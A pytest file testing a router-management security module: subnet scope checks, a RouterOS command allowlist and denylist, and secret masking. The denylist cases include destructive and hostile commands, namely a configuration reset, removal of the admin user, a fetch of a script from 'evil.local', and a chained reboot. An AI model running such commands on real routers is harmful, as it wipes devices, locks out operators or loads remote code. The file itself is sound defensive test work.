import pytest

from security import ensure_in_scope, mask_data, mask_text, validate_commands, ScopeError


def test_scope_validator_allows_inside_and_blocks_outside():
    scope = ["192.168.88.0/24", "10.10.0.0/24"]
    assert ensure_in_scope("192.168.88.1", scope) == "192.168.88.1"
    with pytest.raises(ScopeError):
        ensure_in_scope("192.168.1.1", scope)
    with pytest.raises(ScopeError):
        ensure_in_scope("8.8.8.8", scope)


def test_routeros_allowlist_and_denylist():
    ok, checks = validate_commands(
        [
            "/ip service disable telnet",
            "/ip upnp set enabled=no",
        ]
    )
    assert ok is True
    assert all(c.allowed for c in checks)

    for bad in [
        "/system reset-configuration",
        "/user remove admin",
        "/tool fetch url=http://evil.local/a.rsc",
        "/ip upnp set enabled=no; /system reboot",
    ]:
        ok_bad, _ = validate_commands([bad])
        assert ok_bad is False


def test_secret_masking():
    raw = "login user=admin password=MySecret123 community=private"
    masked = mask_text(raw)
    assert "MySecret123" not in masked
    assert "private" not in masked
    assert "***MASKED***" in masked

    obj = mask_data({"host": "192.168.88.1", "password": "secret", "nested": {"token": "abc"}})
    assert obj["password"] == "***MASKED***"
    assert obj["nested"]["token"] == "***MASKED***"
    assert obj["host"] == "192.168.88.1"
